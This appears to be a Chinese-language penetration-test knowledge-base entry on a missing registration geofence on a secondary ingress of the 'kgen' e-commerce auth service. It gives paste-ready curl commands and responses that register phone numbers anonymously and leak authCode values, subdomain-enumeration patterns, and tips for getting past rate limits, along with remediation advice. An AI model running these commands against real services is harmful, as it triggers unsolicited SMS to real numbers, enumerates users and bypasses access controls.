# kgen 电商后端副 ingress 未挂注册地理围栏（OTP 注册免地域限制 + authCode 明文回显）

## 一、一句话结论

同一套 NestJS 认证服务在公网存在**多个 ingress**：主入口 `prod-api-backend.<domain>` 对
`POST /authentication/register` 实施「仅印度/尼泊尔/孟加拉可注册」地理围栏（非南亚 IP 恒 403），
而副入口 `prod-core-apigw.<domain>` **完全未挂该中间件** —— 任意地区、零凭据、无需伪造任何请求头，
走正常公网直连即 201，并返回 `{"authCode":"<4位明文>","isNewUser":true}`。

与同族已知条目的关系（**机制不同，勿混淆**）：

- kb#881 `kgen-stage-api-cf-ipcountry-geofence-bypass-otp`：**定位源站 IP + 直连源站 + 伪造 `CF-IPCountry` 头**
  才能绕过 stage 围栏；同头打 prod 域名仍 403。
- 本条：**围栏在某个 ingress 上根本没装**。不需要源站 IP、不需要 `CF-IPCountry`、不需要绕 CDN，
  也不受「源站只接受 CF 回源」类加固影响。打法核心是「子域枚举 → 找同后端多 ingress → 逐个对比围栏」。

## 二、前置条件

1. 能枚举目标域名子域（本例 subfinder 204 条，从中筛出 `prod-core-apigw`）。命名规律参考：
   `*-apigw`、`*-api-backend`、`stage-auth-service-*`、`*-core-*`、`*-auth-*`。
2. 零凭据：无账号 / token / Cookie / 浏览器。
3. 无需南亚出口 IP，无需源站 IP。
4. 建议串行、单发间隔 ≥2s（同号重复注册会触发短信配额与频控）。

## 三、复现（命令可直接粘）

```bash
H=prod-core-apigw.<domain>          # 副入口
MAIN=prod-api-backend.<domain>      # 主入口（阴性对照）

# (1) 阳性：任意地区匿名注册
curl -s -i -X POST https://$H/authentication/register \
  -H 'Content-Type: application/json' \
  -d '{"phone_number":"9876543288","countryCode":"+91"}'
# → HTTP/2 201
# {"statusCode":201,"success":true,"message":"User registered successfully",
#  "data":{"authCode":"9822","isNewUser":true}}

# (2) 证明 201 不是 CDN 伪造的空壳：空 body 应直达业务层参数校验
curl -s -X POST https://$H/authentication/register \
  -H 'Content-Type: application/json' -d '{}'
# → HTTP/2 400
# {"statusCode":400,"success":false,
#  "message":["Invalid phone number format","phone_number must be a string",
#             "phone_number should not be empty","countryCode must be a string",
#             "countryCode should not be empty"],"data":{}}

# (3) 阴性对照：同参数打主入口 → 围栏硬拦
curl -s -X POST https://$MAIN/authentication/register \
  -H 'Content-Type: application/json' \
  -d '{"phone_number":"9876543299","countryCode":"+91"}'
# → HTTP/2 403
# {"errCode":"error.geolocation.ip_outside_allowed_regions",
#  "message":"OTP registration is only available in India, Nepal, and Bangladesh.",
#  "statusCode":403,"errTranslationKey":"error.geolocation.ip_outside_allowed_regions"}
```

> 备注：原始记录里那两个头被脱敏器改写成了 `Soucommand execution validation: website` /
> `request-soucommand execution validation: WEB`（疑为 `Source` / `Request-Source`）。
> 它们是前端头族、**非必需**，实测不带也能 201，不要照抄那串乱码。

## 四、判据

| 观测 | 含义 |
|---|---|
| 副入口 201 且 `data.authCode` 为 4 位数字 | 地理围栏在该 ingress 缺失，成立 |
| 副入口空 body 返回 400 字段级校验 | 请求到达 NestJS 业务层，不是 CDN/网关伪造的响应 |
| 主入口同 body、同出口 IP 返回 403 `error.geolocation.ip_outside_allowed_regions` | 围栏只在主 ingress 上挂 → 策略未统一实施 |
| 同号两次 register 得到不同 authCode（1679 / 4800） | authCode 每次轮换，非静态回显 |
| `GET /authentication/token/refresh` → 400 `WRONG / INVALID refresh token`，文案与主入口逐字一致 | 同代码库 |
| `/users/b2c/me`、`/users/b2c/vouchers/my`、`/orders/b2c/users`、`/cart/b2c` 全 404 `ROUTE_NOT_FOUND` | 该主机是同一认证服务的另一 ingress，只挂 register/verify/token-refresh |

## 五、边界（诚实记录，勿超卖）

- 回显的 `authCode` **不能直接换 token**：`POST /authentication/verify` 要求 `authCode` + 短信下发的 `otp` 双因子。
  实测 `{"phone_number":"9876543288","countryCode":"+91","authCode":9822,"otp":9822}`
  → 400 `{"statusCode":400,"success":false,"message":"Invalid OTP (3 attempts remaining)","data":{}}`；
  两次不同号共三次尝试全部 Invalid OTP，尝试计数 3→2→1 递减。
- 传字符串类型 → 400 `["authCode must be a number conforming to the specified constraints",
  "otp must be a number conforming to the specified constraints","otp should not be empty"]`，
  说明 authCode 只是校验容器字段，真实比对因子是短信 otp。
- 因此影响限于：**绕过区域注册限制 + 匿名触发真实短信下发 + `isNewUser` 手机号注册状态枚举 + 内部字段泄露**，
  不含账号接管。若某天 verify 用 authCode 直接换到 accessToken，影响应立即升级为账号接管。

## 六、失败时的常见原因

1. **副入口也 403** → 该实例已把中间件统一挂载（同族不同部署）；继续枚举其它 ingress，并注意
   403 文案是否与主入口逐字节相同（相同=同一中间件）。
2. **404 `ROUTE_NOT_FOUND` / `Cannot POST`** → 打到了业务前端域或非认证 ingress；认证路由只挂在特定子域。
   该后端仅绑定 POST：同路径 GET 一律 404 `Cannot GET`。
3. **429** → 单号重复注册触发频控；换号并把间隔加到 ≥18s（同族 stage 实例实测该阈值）。
4. **201 但无 authCode** → 版本差异，字段可能改名；先用空 body 探字段契约。
5. **拿不到 token 就认为是假漏洞** → 本条的成立点本来就是「围栏缺失 + 字段泄露」，不是账号接管。

## 七、修复建议

1. 地理围栏这类风控中间件放在**共享库 / 网关统一层**，禁止逐 ingress 手工挂载；新增 ingress 必须过配置基线检查。
2. 把所有 ingress 纳入同一份 smoke 测试（同名端点 × 国家矩阵 IN/NP/BD/US/XX/无头）并接入 CI。
3. `authCode` 不得出现在 HTTP 响应体，只能走短信通道；`isNewUser` 不应在注册前暴露。
4. 注册/取码按手机号 + 出口 IP 双维度频控与短信配额。